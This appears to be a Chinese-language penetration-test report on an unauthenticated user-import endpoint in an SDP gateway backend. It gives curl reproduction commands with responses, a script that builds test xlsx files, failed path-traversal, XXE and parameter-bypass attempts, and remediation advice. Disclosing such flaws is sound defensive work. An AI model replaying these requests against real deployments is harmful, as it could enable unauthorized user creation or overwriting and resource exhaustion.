# SDP 前置 uc-bts 用户导入接口 零鉴权可达

## 结论
`POST /v1/file/import` 无任何认证即可进入后端 `uc-bts`（Spring）真实导入 handler：
服务端用 Apache POI 解析上传的 `.xlsx`，并逐行调用后端用户导入业务逻辑。
配套导入页 `/importData.html` 与根页面同样匿名可读，页面直接暴露接口路径与字段名 `file`。

- 路由存在性：`GET /v1/file/import` → `405 WAF/METHOD_NOT_ALLOWED`（Spring 层的 405，不是 404 No handler found）
- 匿名受理：无数据行的 xlsx → `200 0B`
- 进入业务逻辑：有效数据行 → `400 BTS/BAD_REQUEST`，detail 中 `Application:uc-bts`
- 本次上限：后端 `loginMode` 版本校验恒拒（「当前登录模式已经过时，请升级SDK版本」），**未创建任何用户**

## 前置条件
1. 出口能到达目标 SDP 数据面/边缘（本例本机与平台代理不通，需自建 VPS 直连；请求间隔 ≥3s）。
2. `curl --noproxy '*'` + `--resolve <HOST>:443:<EDGE_IP>` 固定 IP 与 SNI（走 CONNECT 代理会得到挂起 / 502 / 0 字节假阴性）。
3. 不需要 `Authorization`、Cookie、`sdp-app-id` 等任何头。
4. 一个 Apache POI 可解析的 `.xlsx`（第 1 行表头，至少 1 条非空数据行）。

## 复现步骤

### 0) 生成最小 xlsx
```python
# pip install openpyxl
from openpyxl import Workbook
wb = Workbook(); ws = wb.active
ws.append(["name", "phone", "idcard"])                 # 表头
ws.append(["zztest", "13800000000", "110101199001011234"])  # 数据行
wb.save("valid.xlsx")

wb2 = Workbook(); wb2.active.append(["name", "phone", "idcard"])
wb2.save("empty.xlsx")                                  # 仅表头，作对照
```

### 1) 匿名读导入页（入口与字段名）
```bash
curl -sS --noproxy '*' --resolve HOST:443:EDGE_IP -D- \
  https://HOST/importData.html
# 200 462B，正文含：
# <form action="/v1/file/import" method="post" enctype="multipart/form-data">
#   <input type="file" name="file">
```

### 2) 确认路由真实存在且只允许 POST
```bash
curl -sS --noproxy '*' --resolve HOST:443:EDGE_IP -D- \
  https://HOST/v1/file/import
# 405 386B {"code":"WAF/METHOD_NOT_ALLOWED",
#           "detail":"Message:Request method 'GET' not supported ...Application:lndangjian"}
# OPTIONS 预检：200，allow: POST，server: kong/3.11.0.2-enterprise-edition
```

### 3) 匿名上传有效 xlsx（主判据）
```bash
curl -sS --noproxy '*' --resolve HOST:443:EDGE_IP -D- \
  -F "file=@valid.xlsx;type=application/octet-stream" \
  https://HOST/v1/file/import
# 400 413B
# {"code":"BTS/BAD_REQUEST","message":"您输入的参数有误，请重新输入。",
#  "detail":"Message:当前登录模式已经过时，请升级SDK版本！ ... Application:uc-bts"}
# 含义：请求已穿透网关、进入真实 handler、POI 解析完成、调用到后端导入逻辑
```

### 4) 对照：仅表头 / 空数据行
```bash
curl -sS --noproxy '*' --resolve HOST:443:EDGE_IP -D- \
  -F "file=@empty.xlsx" https://HOST/v1/file/import
# 200 0B —— 匿名请求被完整受理，行为由后端导入逻辑控制
```

### 5) 匿名基线（用于区分错误语义）
```bash
# 不带 multipart
curl -sS --noproxy '*' --resolve HOST:443:EDGE_IP -X POST https://HOST/v1/file/import
# 400 {"code":"WAF/MULTIPART_EXCEPTION","detail":"Message:Current request is not a multipart request"}

# 不带 file 部件
curl -sS --noproxy '*' --resolve HOST:443:EDGE_IP -X POST -F "x=1" https://HOST/v1/file/import
# 400 {"code":"WAF/REQUIRE_ARGUMENT","detail":"Message:Required request part 'file' is not present"}

# 非 Excel 内容（txt/csv/伪 xlsx）
curl -sS --noproxy '*' --resolve HOST:443:EDGE_IP -F "file=@a.txt" https://HOST/v1/file/import
# 500 {"code":"WAF/INTERNAL_SERVER_ERROR","detail":"Message:null"}  (NPE)
```

## 判据小结
| 观察 | 含义 |
|---|---|
| `/importData.html` 200 且含 `action="/v1/file/import"` | 管理页面与接口匿名暴露 |
| `GET /v1/file/import` 405 | 路由真实存在（非 404） |
| 匿名 POST + 合法 xlsx → 400 且 `Application:uc-bts` | 零鉴权进入真实导入 handler，POI 已解析 |
| 匿名 POST + 仅表头 → 200 0B | 匿名请求被完整受理 |
| 401/403 | 该实例已补鉴权，本结论不成立 |

## 已实测阴性（不要再重复投入）
- **文件名路径穿越落盘**：`filename=../static/zzlndj.html` / `../static/zzlndj.jsp` 上传后 GET 对应路径均 404 → 无落盘、无 Web 可读写入。
- **XXE**：xlsx 内 DOCTYPE 外部实体指向自控 `IP:PORT`，无任何回连 → 解析器未开外部实体。
- **参数绕过 loginMode 校验**：query/form/header 的 `loginMode/type/platform/sdp-user-id/Orgname/login-mode` 等均不改变错误 → 不要再用猜参数的方式硬试。

## 未验证 / 待补
- xlsx 解析是否存在 zip 炸弹/解压膨胀类资源耗尽（未做 DoS 验证，勿在生产盲打）。
- 后端 `loginMode` 版本校验若在别的同类实例上未修，则本接口可直接写入/覆盖用户（需在授权范围、用可控假账号验证）。

## 修复建议
1. `/v1/file/import` 与 `/importData.html` 加强认证与授权（仅管理员、限定 SDP 应用/租户），网关侧默认拒绝未登记匿名路由。
2. 限制上传大小、文件类型与解压规模；解析器关闭外部实体。
3. 下线/修复已过时的导入调用链，避免残留管理功能长期暴露。
